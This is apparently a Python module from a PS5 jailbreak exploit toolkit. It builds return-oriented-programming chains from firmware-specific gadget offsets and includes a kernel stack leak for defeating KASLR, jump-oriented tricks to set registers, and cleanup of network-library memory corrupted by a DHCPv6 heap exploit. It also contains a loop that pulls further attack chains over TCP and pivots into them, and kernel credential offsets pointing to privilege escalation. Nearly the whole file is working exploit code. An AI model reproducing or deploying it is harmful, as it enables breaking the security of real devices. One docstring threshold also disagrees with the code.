"""ROP chain builder, constants, and utilities for PS5 stage3 payloads."""
import struct
from offsets import LC_GADGETS, LK_WRAPPERS, SCENET, KERNEL, get_fw

KERNEL_OFFSETS = KERNEL

_active_fw = None

def set_firmware(fw):
    """Set the active firmware version for all offset lookups.
    Call once at startup before building any ROP chains."""
    global _active_fw, _lc, _lk, _sn
    global LC_POP_RDI, LC_POP_RSI, LC_POP_RDX, LC_POP_RAX, LC_POP_RCX
    global LC_PIVOT, LC_STORE, LC_RET, LC_LOAD_RDI, LC_POP_RBX_R14
    global LC_ADD_RAX_RDI, LC_CALL_RAX, LC_JMP_RAX
    global LK, LK_SYSCTLBYNAME, LK_POP_RBX_R14, LK_KERNEL_DLSYM
    global N_SENDNOTIF, N_PLT_USLEEP, N_PLT_IOCTL, N_PLT_SOCKETEX
    global N_PLT_BIND, N_PLT_LISTEN, N_PLT_ACCEPT, N_PLT_READ, N_PLT_MEMCPY
    global N_PLT_PTHREAD_CREATE, N_PLT_PTHREAD_JOIN, N_PLT_MUTEX_UNLOCK
    global N_SET_SYSCTL, N_GET_SYSCTL
    global N_OFF_CONN_FD, N_OFF_TMR6, N_OFF_TMR6_HEAD
    global N_BUF_RECV, N_DATA_START, N_SESSION_HEAD
    global N_SYNC_OBJ_PTR, N_SYNC_SIGNAL, N_THREAD_EXIT

    _active_fw = fw
    _lc = get_fw(LC_GADGETS, fw)
    _lk = get_fw(LK_WRAPPERS, fw)
    _sn = get_fw(SCENET, fw)

    LC_POP_RDI   = _lc['pop_rdi']
    LC_POP_RSI   = _lc['pop_rsi']
    LC_POP_RDX   = _lc['pop_rdx']
    LC_POP_RAX   = _lc['pop_rax']
    LC_POP_RCX   = _lc['pop_rcx']
    LC_PIVOT     = _lc['pivot']
    LC_STORE     = _lc['store']
    LC_RET       = _lc['ret']
    LC_LOAD_RDI    = _lc['load_rdi']
    LC_POP_RBX_R14 = _lc['pop_rbx_r14']
    LC_ADD_RAX_RDI = _lc.get('add_rax_rdi')
    LC_CALL_RAX    = _lc['call_rax']
    LC_JMP_RAX     = _lc['jmp_rax']

    LK = dict(_lk)
    LK_SYSCTLBYNAME = _lk['sysctlbyname']
    LK_POP_RBX_R14  = _lk['pop_rbx_r14']
    LK_KERNEL_DLSYM = _lk['kernel_dlsym']

    N_SENDNOTIF  = _sn['sendnotif']
    N_PLT_USLEEP = _sn['plt_usleep']
    N_PLT_IOCTL  = _sn['plt_ioctl']
    N_PLT_SOCKETEX = _sn['plt_socketex']
    N_PLT_BIND   = _sn['plt_bind']
    N_PLT_LISTEN = _sn['plt_listen']
    N_PLT_ACCEPT = _sn['plt_accept']
    N_PLT_READ   = _sn['plt_read']
    N_PLT_MEMCPY = _sn['plt_memcpy']
    N_PLT_PTHREAD_CREATE = _sn['plt_pthread_create']
    N_PLT_PTHREAD_JOIN   = _sn['plt_pthread_join']
    N_PLT_MUTEX_UNLOCK   = _sn['plt_pthread_mutex_unlock']
    N_SET_SYSCTL = _sn['set_sysctl']
    N_GET_SYSCTL = _sn['get_sysctl']

    N_OFF_CONN_FD    = _sn['buf_recv'] + 0x1000
    N_OFF_TMR6       = _sn['timer_mgr']
    N_OFF_TMR6_HEAD  = _sn['timer_mgr'] + 8
    N_BUF_RECV       = _sn['buf_recv']
    N_DATA_START     = _sn['data_start']
    N_SESSION_HEAD   = _sn['session_head']
    N_SYNC_OBJ_PTR   = _sn['sync_obj_ptr']
    N_SYNC_SIGNAL    = _sn.get('sync_signal')
    N_THREAD_EXIT    = _sn.get('thread_exit')

set_firmware('13.20')

# ═══════════════════════════════════════════════════════════════════
# Kernel structure offsets (universal across PS5 FW)
# ═══════════════════════════════════════════════════════════════════
PROC_P_UCRED   = 0x40;  PROC_P_FD     = 0x48
PROC_P_PID     = 0xBC;  PROC_P_VMSPACE = 0x200
PROC_P_DYNLIB  = 0x3E8

UCRED_CR_UID       = 0x04;  UCRED_CR_RUID      = 0x08
UCRED_CR_SVUID     = 0x0C;  UCRED_CR_NGROUPS   = 0x10
UCRED_CR_RGID      = 0x14;  UCRED_CR_SVGID     = 0x18
UCRED_CR_PRISON    = 0x30
UCRED_CR_SCECAPS1  = 0x60;  UCRED_CR_SCECAPS0  = 0x68

AF_ROUTE = 17; AF_INET = 2; AF_UNIX = 1
SOCK_RAW = 3; SOCK_STREAM = 1; SOCK_DGRAM = 2
RTM_VERSION = 5; RTM_GET = 4
RTA_DST = 0x01; RTA_AUTHOR = 0x40
FIONBIO = 0x8004667E; PAGE_SIZE = 0x4000

JB_ATTR   = 0x80

# ═══════════════════════════════════════════════════════════════════
# AIO constants
# ═══════════════════════════════════════════════════════════════════
AIO_REQ_SIZE = 0x28


# ═══════════════════════════════════════════════════════════════════
# Helpers
# ═══════════════════════════════════════════════════════════════════

def pk(v):
    return struct.pack('<Q', v & 0xFFFFFFFFFFFFFFFF)


def wrap(chain, base_addr):
    """[+0x38]=new_rsp(base+0x48), [+0x48]=dummy, [+0x50+]=chain."""
    hdr = bytearray(0x50)
    struct.pack_into('<Q', hdr, 0x38, base_addr + 0x48)
    return bytes(hdr) + chain


def build_rtm_get():
    """Build RTM_GET message for KASLR leak.

    sizeof(rt_msghdr) = 0x98 on PS5 (FreeBSD x86_64).
    DST at +0x98: oversized sin_len=0x58 → kernel copies extra stack bytes.
    AUTHOR at +0xF0: sin_len=0xFF → 255 bytes of kernel stack leaked.
    Total: 0x1EF bytes.
    """
    m = bytearray(0x1EF)
    # rt_msghdr
    struct.pack_into('<H', m, 0x00, 0x98)   # rtm_msglen (updated below)
    m[0x02] = RTM_VERSION                     # rtm_version = 5
    m[0x03] = RTM_GET                         # rtm_type = 4
    struct.pack_into('<i', m, 0x0C, RTA_DST | RTA_AUTHOR)  # rtm_addrs = 0x41
    struct.pack_into('<i', m, 0x14, 0x1234)  # rtm_seq

    # DST sockaddr_in at +0x98 (right after rt_msghdr)
    m[0x98] = 0x58                            # sin_len = 0x58 (oversized!)
    m[0x99] = AF_INET                         # sin_family = 2
    struct.pack_into('<I', m, 0x9C, 0x0100007F)  # sin_addr = 127.0.0.1

    # Update rtm_msglen after DST
    struct.pack_into('<H', m, 0x00, 0x98 + 0x58)  # = 0xF0

    # AUTHOR sockaddr at +0xF0
    m[0xF0] = 0xFF                            # sin_len = 0xFF (oversized!)
    m[0xF1] = 28                               # sin_family = AF_INET6

    # Final rtm_msglen
    struct.pack_into('<H', m, 0x00, 0x98 + 0x58 + 0xFF)  # = 0x1EF

    return bytes(m)


def _build_aio_reqs(count, fd=0xFFFFFFFF, nbyte=0, buf_addr=0, result_addr=0):
    """Build an array of SceKernelAioRWRequest structures."""
    data = bytearray(count * AIO_REQ_SIZE)
    for i in range(count):
        off = i * AIO_REQ_SIZE
        struct.pack_into('<Q', data, off + 0x00, 0)          # offset
        struct.pack_into('<Q', data, off + 0x08, nbyte)      # nbyte
        struct.pack_into('<Q', data, off + 0x10, buf_addr)   # buf
        struct.pack_into('<Q', data, off + 0x18, result_addr) # result
        struct.pack_into('<i', data, off + 0x20, fd if fd < 0x80000000 else fd - 0x100000000)
    return bytes(data)


# ═══════════════════════════════════════════════════════════════════
# ROP chain builder
# ═══════════════════════════════════════════════════════════════════

class Rop:
    def __init__(self, N, LC, LK_base, base_addr):
        self.N, self.LC, self.LK_base = N, LC, LK_base
        self.base = base_addr
        self.buf = bytearray()
        self._links = []
        self._has_ending = False

    def pos(self): return len(self.buf)
    def addr(self, off): return self.base + off
    def _lc(self, o): return self.LC + o
    def _lk(self, name): return self.LK_base + LK[name]
    def _n(self, o): return self.N + o

    def qw(self, v): self.buf += pk(v)
    def nop(self): self.qw(self._lc(LC_RET))
    def pop_rdi(self, v): self.qw(self._lc(LC_POP_RDI)); self.qw(v)
    def pop_rsi(self, v): self.qw(self._lc(LC_POP_RSI)); self.qw(v)
    def pop_rdx(self, v): self.qw(self._lc(LC_POP_RDX)); self.qw(v)
    def pop_rcx(self, v): self.qw(self._lc(LC_POP_RCX)); self.qw(v)
    def pop_rax(self, v): self.qw(self._lc(LC_POP_RAX)); self.qw(v)
    def store(self): self.qw(self._lc(LC_STORE))
    def pivot(self): self.qw(self._lc(LC_PIVOT))

    def call_lk(self, name): self.qw(self._lk(name))
    def call_n(self, off): self.qw(self._n(off))

    def align(self):
        """Add NOP if needed so the NEXT function call lands at an odd index.
        Call this before starting a pop_rdi/rsi/rdx/rcx + call sequence.
        Any number of 2-entry pops followed by a 1-entry call preserves parity."""
        if (self.pos() // 8) % 2 == 0:
            self.nop()

    def notif(self, addr): self.align(); self.pop_rdi(addr); self.call_n(N_SENDNOTIF)
    def notif_slot(self):
        """Emit a patchable notification. Returns the slot offset to patch
        with r.set(slot, r.addr(msg_data_off)). Align is done first."""
        self.align()
        slot = self.pos() + 8
        self.pop_rdi(0)
        self.call_n(N_SENDNOTIF)
        return slot
    def sleep(self, us): self.align(); self.pop_rdi(us); self.call_n(N_PLT_USLEEP)

    def phase0(self):
        """Standard chain startup: pipe2 x2 + full net state repair."""
        self.pop_rdi(0); self.pop_rsi(0); self.call_lk('pipe2')
        self.pop_rdi(0); self.pop_rsi(0); self.call_lk('pipe2')
        self.repair_net_state()

    def repair_timer_mgr(self):
        """Null out the timer_mgr head pointer corrupted by the exploit's heap unlink.
        Call after PHASE0 so subsequent timer ticks don't follow a dangling pointer."""
        self.pop_rax(0)
        self.pop_rdi(self.N + N_OFF_TMR6_HEAD)
        self.store()

    def repair_net_state(self):
        """Full repair of libSceNet data section after DHCPv6 exploit.

        Fixes all corruption from the exploit's exchanges:
          - timer_mgr_head (N+0x65230): zeroed (dangling timer chain)
          - data_start (N+0x49160): restored to N+0x49170
          - session_list_head (N+0x65218,0x65220): zeroed (dangling fake session)
          - BSS unlink artifacts (N+0x50008,0x50010): zeroed
          - NetPool free list (pool+0x10,0x18): zeroed (DNS overflow inserted
            fake chunk into free list → corrupts allocator → libssl2 OOM)"""
        N = self.N
        LOAD = self.LC + LC_LOAD_RDI
        tmr = N_OFF_TMR6
        sh = N_SESSION_HEAD

        # Zero: timer_mgr, session_list, BSS artifacts, ALL DHCPv6 globals
        self.pop_rax(0)
        self.pop_rdi(N + N_OFF_TMR6_HEAD);  self.store()
        self.pop_rdi(N + tmr + 0x10);       self.store()  # timer free_head
        self.pop_rdi(N + tmr + 0x18);       self.store()  # timer free_tail
        self.pop_rdi(N + sh);               self.store()  # session_list.next
        self.pop_rdi(N + sh + 8);           self.store()  # session_list.prev
        self.pop_rdi(N + 0x50008);          self.store()  # BSS unlink artifact
        self.pop_rdi(N + 0x50010);          self.store()  # BSS unlink artifact
        # Zero DHCPv6 globals: fds, thread, memory, state flags
        for off in range(sh, sh + 0x58, 8):
            self.pop_rdi(N + off);          self.store()
        # Restore data_start to correct buffer base
        self.pop_rax(N + N_BUF_RECV)
        self.pop_rdi(N + N_DATA_START)
        self.store()
        # Release sceNetSync(3) — the DHCPv6 thread holds this lock.
        # Unlock mutex, then signal so the next waiter can proceed.
        self.pop_rdi(N + N_SYNC_OBJ_PTR)
        self.qw(LOAD)                       # RAX = sync_obj ptr
        unlock_slot = self.pos() + 8
        self.pop_rdi(0)
        self.store()                         # save for unlock
        # Unlock mutex (sync_obj + 0x00 = mutex)
        self.align()
        self.set(unlock_slot, self.addr(self.pos() + 8))
        self.pop_rdi(0)                      # patched to sync_obj
        self.qw(N + N_PLT_MUTEX_UNLOCK)
        # Signal: sceNetSyncSignal(sync_id=3, value=1)
        # This sets signal value and broadcasts condvar.
        self.align()
        self.pop_rdi(N + N_SYNC_OBJ_PTR)
        self.qw(LOAD)                       # RAX = sync_obj
        sig_slot = self.pos() + 8
        self.pop_rdi(0)
        self.store()
        self.align()
        self.set(sig_slot, self.addr(self.pos() + 8))
        self.pop_rdi(0)                      # patched to sync_obj
        self.pop_rsi(1)                      # signal value = 1
        self.qw(N + N_SYNC_SIGNAL)

    def call5_lk(self, name, a1, a2, a3, a4):
        """Call a 5-arg LK function.  5th arg (R8) is stale — OK for
        sysctlbyname writes (R8 ≥ 4) and aio_multi_wait mode 0 (unused)."""
        self.pop_rdi(a1); self.pop_rsi(a2); self.pop_rdx(a3); self.pop_rcx(a4)
        self.call_lk(name)

    def sysctlbyname_read(self, name_addr, out_addr, lenp_addr):
        """sysctlbyname(name, out, &len, NULL, 0) — read a sysctl value."""
        self.align()
        self.call5_lk('sysctlbyname', name_addr, out_addr, lenp_addr, 0)

    def sysctlbyname_write(self, name_addr, val_addr):
        """sysctlbyname(name, 0, 0, &val, 4) — write a sysctl int.
        R8=newlen must be 4 (sizeof(int)). Set via JOP."""
        LK_MOV_R8_RBX_CALL_R14 = 0x2BEBE
        self.align()
        self.qw(self.LK_base + LK_POP_RBX_R14)
        self.qw(4)                            # rbx = 4 → R8 = newlen
        self.qw(self._lc(LC_POP_RDI))        # r14 = trash eater
        self.qw(self.LK_base + LK_MOV_R8_RBX_CALL_R14)
        self.pop_rdi(name_addr); self.pop_rsi(0)
        self.pop_rdx(0); self.pop_rcx(val_addr)
        self.call_lk('sysctlbyname')

    def sysctl_read(self, mib_addr, miblen, out_addr, lenp_addr):
        """__sysctl(mib, len, out, &outlen, NULL, 0).
        R8/R9 are stale but ignored since newp(RCX)=0."""
        self.align()
        self.pop_rdi(mib_addr); self.pop_rsi(miblen)
        self.pop_rdx(out_addr); self.pop_rcx(lenp_addr)
        self.call_lk('__sysctl')

    def ioctl_n(self, fd, request, arg):
        """ioctl(fd, request, arg) via libSceNet PLT — 3 args."""
        self.align()
        self.pop_rdi(fd); self.pop_rsi(request); self.pop_rdx(arg)
        self.call_n(N_PLT_IOCTL)

    def aio_multi_wait_mode0(self, ids_addr, nids, states_addr, timeout_addr):
        """Call aio_multi_wait(ids, nids, states, mode=0, timeout) via JOP.

        R8 (timeout) has no pop gadget. Uses a 4-step JOP:
        1. pop rbx=timeout, pop r14=pop_rdi_gadget (trash eater)
        2. mov r8,rbx; call r14 → sets R8, call eats its own return addr
        3. pop rax/rdi/rsi/rdx/rcx to set remaining regs
        4. mov r10,rcx; syscall; ret → raw aio_multi_wait
        """
        LK_MOV_R8_RBX_CALL_R14 = 0x2BEBE  # mov r8, rbx; call r14

        # Step 1: set RBX=timeout, R14=pop_rdi (to eat the call's return addr)
        self.align()
        self.qw(self.LK_base + LK_POP_RBX_R14)
        self.qw(timeout_addr)
        self.qw(self._lc(LC_POP_RDI))  # R14 = pop rdi; ret gadget

        # Step 2: mov r8, rbx; call r14
        # call pushes return addr, jumps to pop_rdi which pops it, returns here
        self.qw(self.LK_base + LK_MOV_R8_RBX_CALL_R14)

        # Step 3: set up syscall args (R8 preserved through pops)
        SYS_AIO_MULTI_WAIT = 0x297
        LK_CLEAN_SYSCALL = 0x3D7   # mov r10,rcx; syscall; ret (no jb error path)

        self.pop_rax(SYS_AIO_MULTI_WAIT)
        self.pop_rdi(ids_addr)
        self.pop_rsi(nids)
        self.pop_rdx(states_addr)
        self.pop_rcx(0)             # mode = 0 → R10

        # Step 4: clean syscall entry (mov r10,rcx; syscall; ret — no jb fallthrough)
        self.qw(self.LK_base + LK_CLEAN_SYSCALL)

    def halt(self):
        if (self.pos() // 8) % 2 == 0:
            self.nop()
        self.sleep(0x7FFFFFFF)
        self._has_ending = True

    def exit_thread(self):
        """Cleanly terminate the current thread via thr_exit(NULL).
        WARNING: crashes if the thread holds a lock — use exit_thread_clean()
        for the DHCPv6 timer thread which holds sceNetSync(3)."""
        SYS_THR_EXIT = 431
        SYSCALL_GADGET = 0x427  # mov r10,rcx; syscall; ret (in libkernel)
        if (self.pos() // 8) % 2 == 0:
            self.nop()
        self.pop_rax(SYS_THR_EXIT)
        self.pop_rdi(0)
        self.qw(self.LK_base + SYSCALL_GADGET)
        self._has_ending = True

    def exit_thread_clean(self):
        """Full DHCPv6 teardown + thread exit, enabling re-exploitation.

        Replicates sceNetAddrConfig6Stop's cleanup path:
          1. Close DHCPv6 socket (N+0x65248), RA socket (N+0x6524c), epoll (N+0x65250)
          2. Zero all DHCPv6 globals (0x65248-0x65268)
          3. SignalDhcp6EventLoop() — releases sceNetSync(3)
          4. sceNetThreadExit() — calls scePthreadExit(0)

        After this, sceNetAddrConfig6Start can reinitialize from scratch.
        NOTE: currently causes crash on "Test Internet Connection" — use halt=True instead."""
        LOAD = self.LC + LC_LOAD_RDI       # mov rax,[rdi]; ret
        N_SIGNAL_EVENTLOOP = 0x205d0
        N_THREAD_EXIT      = 0x1ba0

        # Close 3 fds: load fd from global, store into close's RDI, call close
        for fd_global in [0x65248, 0x6524c, 0x65250]:
            self.pop_rdi(self.N + fd_global)
            self.qw(LOAD)                   # RAX = fd value
            fd_slot = self.pos() + 8
            self.pop_rdi(0)
            self.store()                    # [fd_slot] = fd
            self.align()
            self.set(fd_slot, self.addr(self.pos() + 8))
            self.pop_rdi(0)                 # patched with fd
            self.call_lk('close')

        # Zero DHCPv6 globals: 0x65248 through 0x65270 (5 qwords)
        self.pop_rax(0)
        for off in [0x65248, 0x65250, 0x65258, 0x65260, 0x65268]:
            self.pop_rdi(self.N + off)
            self.store()

        # Release sync lock + exit thread
        self.align()
        self.call_n(N_SIGNAL_EVENTLOOP)
        self.align()
        self.call_n(N_THREAD_EXIT)
        self._has_ending = True

    def tcp_send(self, length):
        """Send `length` bytes to PC via the exploit's TCP connection.
        Returns the buf_slot offset — caller patches it with r.set(buf_slot, r.addr(data)).
        Call AFTER emitting all code that produces the data to send."""
        conn_fd_loc = self.N + N_OFF_CONN_FD
        self.align()
        _mcpy_dst = self.pos() + 8
        self.pop_rdi(0)
        self.pop_rsi(conn_fd_loc)
        self.pop_rdx(8)
        self.call_n(N_PLT_MEMCPY)

        _tcp_fd = self.target()
        self.pop_rdi(0)
        buf_slot = self.pos() + 8
        self.pop_rsi(0)               # → data buffer (caller patches)
        self.pop_rdx(length)
        self.call_lk('write')

        self.set(_mcpy_dst, self.addr(_tcp_fd))
        return buf_slot

    def reload_loop(self, dest, size=0x10000, conn_fd_loc=None, pre_sleep_us=0):
        """Read next ROP chain from TCP and pivot to it.
        dest: address to read the new chain into (and pivot to).
        pre_sleep_us: microseconds to sleep before read(), giving TCP time
            to reassemble multi-segment chains (0 = no sleep).
        Emits code + data; call AFTER all other code, BEFORE r.build().
        Returns nothing — this is a terminal sequence (never returns)."""
        if conn_fd_loc is None:
            conn_fd_loc = self.N + N_OFF_CONN_FD

        if pre_sleep_us:
            self.sleep(pre_sleep_us)

        # memcpy conn_fd → read's fd slot
        self.align()
        mcpy_dst = self.pos() + 8
        self.pop_rdi(0)
        self.pop_rsi(conn_fd_loc)
        self.pop_rdx(8)
        self.call_n(N_PLT_MEMCPY)

        # recvfrom(conn_fd, dest, size, MSG_WAITALL, NULL, NULL)
        # MSG_WAITALL ensures the kernel waits for ALL bytes — no partial reads.
        # R8=NULL via JOP (pop rbx=0, mov r8,rbx, call r14 eats return addr).
        MSG_WAITALL = 0x40
        LK_MOV_R8_RBX_CALL_R14 = 0x2BEBE
        SYS_RECVFROM = 0x1D
        LK_CLEAN_SYSCALL = 0x3D7

        self.align()
        self.qw(self.LK_base + LK_POP_RBX_R14)
        self.qw(0)                                # rbx = 0 → R8 = NULL
        self.qw(self._lc(LC_POP_RDI))            # r14 = trash eater
        self.qw(self.LK_base + LK_MOV_R8_RBX_CALL_R14)

        self.pop_rax(SYS_RECVFROM)
        rd_fd = self.target()
        self.pop_rdi(0)                           # fd (patched by memcpy)
        rsi_recv = self.pos() + 8
        self.pop_rsi(0)                           # buf = dest (patched)
        self.pop_rdx(size)                        # len
        self.pop_rcx(MSG_WAITALL)                 # flags → R10
        self.qw(self.LK_base + LK_CLEAN_SYSCALL) # mov r10,rcx; syscall; ret

        # pivot to new chain (dest has [+0x38]=new_rsp from wrap())
        pivot_slot = self.pos() + 8
        self.pop_rdi(0)
        self.pivot()

        # patch forward references
        self.set(mcpy_dst, self.addr(rd_fd))
        self.set(rsi_recv, dest)
        self.set(pivot_slot, dest)
        self._has_ending = True

    def store_slot(self):
        off = self.pos() + 8
        self.pop_rdi(0); self.store()
        return off

    def target(self):
        return self.pos() + 8

    def link(self, s, t):
        self._links.append((s, t))

    def place(self, data):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos()
        self.buf += data
        while self.pos() % 8: self.buf += b'\x00'
        return off

    def place_qw(self, v):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos(); self.qw(v); return off

    def zeros(self, n):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos(); self.buf += b'\x00' * n
        while self.pos() % 8: self.buf += b'\x00'
        return off

    def set(self, off, v):
        struct.pack_into('<Q', self.buf, off, v & 0xFFFFFFFFFFFFFFFF)

    def validate(self):
        """Check that the first few qwords look like code addresses, not data.
        Catches the common bug of placing string data before ROP gadgets.
        Only flags values where >=4 of the 8 bytes are printable ASCII."""
        if len(self.buf) < 16:
            return
        for i in range(min(4, len(self.buf) // 8)):
            qw = struct.unpack_from('<Q', self.buf, i * 8)[0]
            if qw == 0:
                continue
            chunk = self.buf[i*8:i*8+8]
            n_printable = sum(1 for b in chunk if 0x20 <= b <= 0x7E)
            if n_printable >= 5:
                raise ValueError(
                    f'Chain validation: qword {i} at offset 0x{i*8:x} looks like '
                    f'ASCII data ({chunk!r}), not a gadget. '
                    f'Did you place() data before ROP code?')

    def build(self, auto_ending=True):
        if auto_ending and not self._has_ending:
            self.exit_thread_clean()
        for s, t in self._links:
            struct.pack_into('<Q', self.buf, s, self.addr(t))
        self.validate()
        return bytes(self.buf)
